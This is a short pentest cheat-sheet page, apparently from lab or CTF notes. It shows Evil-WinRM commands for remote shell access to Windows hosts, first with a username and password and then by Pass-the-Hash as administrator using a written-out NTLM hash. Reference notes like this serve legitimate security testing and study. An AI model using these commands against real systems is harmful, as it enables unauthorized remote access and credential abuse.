---
icon: windows
description: Evil-WinRM credentialed access and Pass-the-Hash authentication against WinRM.
layout:
  description:
    visible: false
---

# Evil-WinRM - Credentials

### **Evil-WinRM - Credentialed Access**

Connect to a remote system via **Evil-WinRM** using specified credentials.

```bash
evil-winrm -i 10.10.11.152 -u '<user>' -p '<password>' -S
```

<figure><img src="../../.gitbook/assets/image (1613).png" alt=""><figcaption></figcaption></figure>

### **Pass-the-Hash with Evil-WinRM**

Once the hash is available, use it for Pass-the-Hash authentication and connect to the target with `evil-winrm`:

```bash
evil-winrm  -i 10.10.11.35 -u administrator -H 2b87e7c93a3e8a0ea4a581937016f341
```

<figure><img src="../../.gitbook/assets/{97029CC7-1C0D-4857-984D-5B10A40D1DD8}.png" alt=""><figcaption></figcaption></figure>
